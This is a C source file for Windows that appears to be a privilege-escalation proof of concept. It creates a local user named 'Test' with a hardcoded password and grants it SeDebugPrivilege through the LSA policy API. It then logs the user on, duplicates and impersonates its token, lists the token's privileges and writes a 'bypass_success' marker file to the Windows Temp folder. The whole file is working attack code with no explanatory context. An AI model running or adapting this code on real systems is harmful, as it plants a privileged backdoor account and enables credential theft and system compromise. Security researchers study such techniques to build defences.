#include <windows.h>
#include <stdio.h>
#include <lm.h>
#include <sddl.h>
#include <wchar.h>
#include <ntsecapi.h>

LPWSTR newUser() {
   USER_INFO_1 ui;
   DWORD dwLevel = 1;
   DWORD dwError = 0;
   NET_API_STATUS nStatus;

   ui.usri1_name = (LPWSTR)L"Test";
   ui.usri1_password = (LPWSTR)L"ComplexPass!@#123";
   ui.usri1_priv = USER_PRIV_USER;
   ui.usri1_home_dir = NULL;
   ui.usri1_comment = (LPWSTR)L"test";
   ui.usri1_flags = UF_SCRIPT;
   ui.usri1_script_path = NULL;

   nStatus = NetUserAdd(
    NULL,
    1,
    (LPBYTE)&ui,
    &dwError
   );

   if (nStatus != NERR_Success) {
        wprintf(L"Error Creating User %d\n", nStatus);
        return ui.usri1_name;
   } else {
    wprintf(L"Created User %ls\n", ui.usri1_name);
   }
   return ui.usri1_name;

}

PSID getUserSid(LPWSTR username) {
    DWORD sidSize = 0;
    DWORD domainSize = 0;
    SID_NAME_USE sidNameUse;
    
    LookupAccountNameW(NULL, username, NULL, &sidSize, NULL, &domainSize, &sidNameUse);
    if (sidSize == 0) {
        wprintf(L"Error getting SID size: %lu\n", GetLastError());
        return NULL;
    }
    PSID sid = (PSID)malloc(sidSize);
    LPWSTR domainName = (LPWSTR)malloc(domainSize * sizeof(WCHAR));
   if (LookupAccountNameW(
        NULL,
        username,
        sid,
        &sidSize,
        domainName,
        &domainSize,
        &sidNameUse
    )) {
        LPWSTR stringSID = NULL;
        if (ConvertSidToStringSidW(sid, &stringSID)) {
            wprintf(L"Found User SID: %ls\n", stringSID);
            LocalFree(stringSID);
        } 
        free(domainName);
        return sid;
    }
    
   free(sid);
   free(domainName);
   return NULL;
}

void enablePriv(PSID sid) {
    LSA_HANDLE policyHandle;
    NTSTATUS nStatus;
    LSA_OBJECT_ATTRIBUTES objAttr;
    ZeroMemory(&objAttr, sizeof(objAttr));
    nStatus = LsaOpenPolicy(NULL, &objAttr, POLICY_ALL_ACCESS, &policyHandle);
    if (nStatus != 0x00000000) {
        wprintf(L"Error Getting Policy %d\n", nStatus);
        LsaClose(policyHandle);
        return;
    }
    LSA_UNICODE_STRING privilege;
    wchar_t name[] = L"SeDebugPrivilege";
    privilege.Buffer = name;
    privilege.Length = wcslen(name) * sizeof(wchar_t);
    privilege.MaximumLength = (wcslen(name) + 1) * sizeof(wchar_t);

    nStatus = LsaAddAccountRights(policyHandle,sid, &privilege,1);
    if (nStatus != 0x00000000) {
         wprintf(L"Error Adding Privilege %d\n", nStatus);
         LsaClose(policyHandle);
         return;
    };
    wprintf(L"Succesfully Added Privileges\n");
    LsaClose(policyHandle);
}

HANDLE logonUser() {

    LPWSTR username = (LPWSTR)L"Test";
    LPWSTR password = (LPWSTR)L"ComplexPass!@#123";
    HANDLE hImpersonationToken = NULL;
    HANDLE hPrimaryToken = NULL;
    BOOL result = LogonUserW(username, NULL, password, LOGON32_LOGON_NETWORK, LOGON32_PROVIDER_DEFAULT, &hImpersonationToken);
    
    if(!result) {
        wprintf(L"LogonUserW failed. Error: %lu\n", GetLastError());
        return NULL;
    } 
    wprintf(L"Successfully obtained Network Token for %ls\n", username);
    result = DuplicateTokenEx(hImpersonationToken, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &hPrimaryToken);
    CloseHandle(hImpersonationToken);
    if (!result) {
        wprintf(L"DuplicateTokenEx failed. Error: %lu\n", GetLastError());
        return NULL;
    }

    wprintf(L"Successfully obtained Primary Network Token for %ls\n", username);
    return hPrimaryToken;
}

void impersonateAndPrintPrivs(HANDLE phtoken) {
    if (phtoken == NULL) return;

    if (ImpersonateLoggedOnUser(phtoken)) {
        wprintf(L"Thread now impersonating Test\n");

        DWORD dwSize = 0;
        GetTokenInformation(phtoken, TokenPrivileges, NULL, 0, &dwSize);
        
        PTOKEN_PRIVILEGES pPrivs = (PTOKEN_PRIVILEGES)malloc(dwSize);
        if (GetTokenInformation(phtoken, TokenPrivileges, pPrivs, dwSize, &dwSize)) {
            for (DWORD i = 0; i < pPrivs->PrivilegeCount; i++) {
                wchar_t privName[256];
                DWORD nameLen = 256;
                if (LookupPrivilegeNameW(NULL, &pPrivs->Privileges[i].Luid, privName, &nameLen)) {
                    wprintf(L"Privilege: %ls\n", privName);
                }
            }
        }

        FILE* f = _wfopen(L"C:\\Windows\\Temp\\bypass_success.txt", L"w");
        if (f) {
            fwprintf(f, L"Success");
            fclose(f);
            wprintf(L"Wrote to C:\\Windows\\Temp\\bypass_success.txt\n");
        }

        free(pPrivs);
        RevertToSelf();
    } else {
        wprintf(L"Error: %lu\n", GetLastError());
    }
}

int main() {
    LPWSTR user = newUser();
    if (user != NULL) {
        PSID sid = getUserSid(user);
        if (sid != NULL) {
            enablePriv(sid);
            HANDLE phtoken = logonUser();
            if (phtoken != NULL) {
                impersonateAndPrintPrivs(phtoken);
                CloseHandle(phtoken);
            }
            free(sid); 
        }
    }
    return 0;
}